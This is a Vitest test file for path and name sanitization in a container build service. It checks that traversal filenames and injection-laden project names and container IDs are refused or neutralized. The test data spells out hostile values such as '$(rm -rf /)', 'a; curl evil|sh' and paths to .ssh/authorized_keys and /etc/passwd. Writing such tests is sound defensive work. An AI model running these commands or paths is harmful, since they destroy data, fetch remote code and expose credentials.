import { describe, it, expect } from 'vitest';
import { join, resolve } from 'path';
import {
  builderImageName,
  CONTAINER_ID_PATTERN,
  IMAGE_NAME_PATTERN,
  safeProjectPath,
  UnsafePathError,
} from '../../src/api/builder-safety.js';

const root = resolve('/tmp/aegis-builds/build-1');

describe('safeProjectPath', () => {
  it.each([
    '../../.ssh/authorized_keys',
    '../build-2/index.js',
    'src/../../escape.txt',
    'a/b/../../../etc/passwd',
    '..',
    '/etc/passwd',
    '/tmp/aegis-builds/build-1/../x',
    'C:/Windows/win.ini',
    'c:evil',
    '..\\..\\windows\\system32',
    'src\\index.js',
    'file\0.txt',
    '',
    '.',
    './',
    'a'.repeat(256),
  ])('refuses %j', (filename) => {
    expect(() => safeProjectPath(root, filename)).toThrow(UnsafePathError);
  });

  it.each([
    ['index.html', 'index.html'],
    ['src/App.jsx', 'src/App.jsx'],
    ['./package.json', 'package.json'],
    ['public/..hidden', 'public/..hidden'],
    ['a/./b.txt', 'a/b.txt'],
  ])('keeps %j inside the project', (filename, expected) => {
    expect(safeProjectPath(root, filename)).toBe(join(root, expected));
  });
});

describe('builder names', () => {
  it('derives an image name that cannot carry shell or docker options', () => {
    for (const name of ['My App', '$(rm -rf /)', '--privileged', 'a; curl evil|sh', 'x'.repeat(500), '!!!']) {
      const image = builderImageName(name);
      expect(image).toMatch(IMAGE_NAME_PATTERN);
    }
    expect(builderImageName('$(rm -rf /)')).toBe('aegis---rm--rf---:latest');
  });

  it('accepts only hex container ids', () => {
    expect(CONTAINER_ID_PATTERN.test('a'.repeat(64))).toBe(true);
    expect(CONTAINER_ID_PATTERN.test('3f4e5d6c7b8a')).toBe(true);
    expect(CONTAINER_ID_PATTERN.test('abc; rm -rf /')).toBe(false);
    expect(CONTAINER_ID_PATTERN.test('--help')).toBe(false);
  });
});
